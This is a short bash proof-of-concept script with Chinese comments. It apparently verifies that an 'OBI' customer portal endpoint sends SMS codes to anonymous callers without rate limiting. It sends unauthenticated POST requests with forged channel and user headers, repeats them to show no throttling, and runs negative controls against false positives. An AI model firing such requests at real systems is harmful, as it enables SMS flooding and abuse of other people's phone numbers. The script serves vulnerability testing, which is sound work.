#!/usr/bin/env bash
# OBI 客户门户 /obi/usuarios/api/claves/sms 匿名发码复现
# 前置：目标为 OBI 系门户模块；本机有代理时必须 --noproxy '*' 直连。
# 用法：bash obi_claves_sms_unauth.sh https://<HOST> [id_persona] [telefono]

set -u
HOST="${1:-https://personas.example.com}"
ID="${2:-99887766}"
TEL="${3:-1100000000}"
URL="${HOST%/}/obi/usuarios/api/claves/sms"

send() {
  curl -sS --noproxy '*' -i -X POST "$URL" \
    -H 'Content-Type: application/json' \
    -H 'X-Canal: obi' \
    -H 'X-Aplicacion: fe-usuarios' \
    -H 'X-Usuario: fe-usuarios' \
    -d "{\"id_persona\":\"$ID\",\"telefono\":\"$TEL\"}"
}

echo '=== [1] 首次发送（预期 202 + identificador UUID36）==='
send; echo

echo '=== [2] 3 秒后同参数重发（UUID 变化 = 无即时幂等/频控）==='
sleep 3
send; echo

echo '=== [3] 负控 A：缺 id_persona（预期 400 no puede ser null）==='
curl -sS --noproxy '*' -i -X POST "$URL" \
  -H 'Content-Type: application/json' \
  -H 'X-Canal: obi' -H 'X-Aplicacion: fe-usuarios' -H 'X-Usuario: fe-usuarios' \
  -d "{\"telefono\":\"$TEL\"}"; echo

echo '=== [4] 负控 B：telefono 长度非法（预期 400 debe estar entre 9 y 15）==='
curl -sS --noproxy '*' -i -X POST "$URL" \
  -H 'Content-Type: application/json' \
  -H 'X-Canal: obi' -H 'X-Aplicacion: fe-usuarios' -H 'X-Usuario: fe-usuarios' \
  -d "{\"id_persona\":\"$ID\",\"telefono\":\"1\"}"; echo

echo
echo '判据：步骤1/2 均 202 且 identificador 不同 → 未授权发码 + 无即时频控成立。'
echo '      步骤3/4 的 400 差异化文案用于排除通配 200 假阳性。'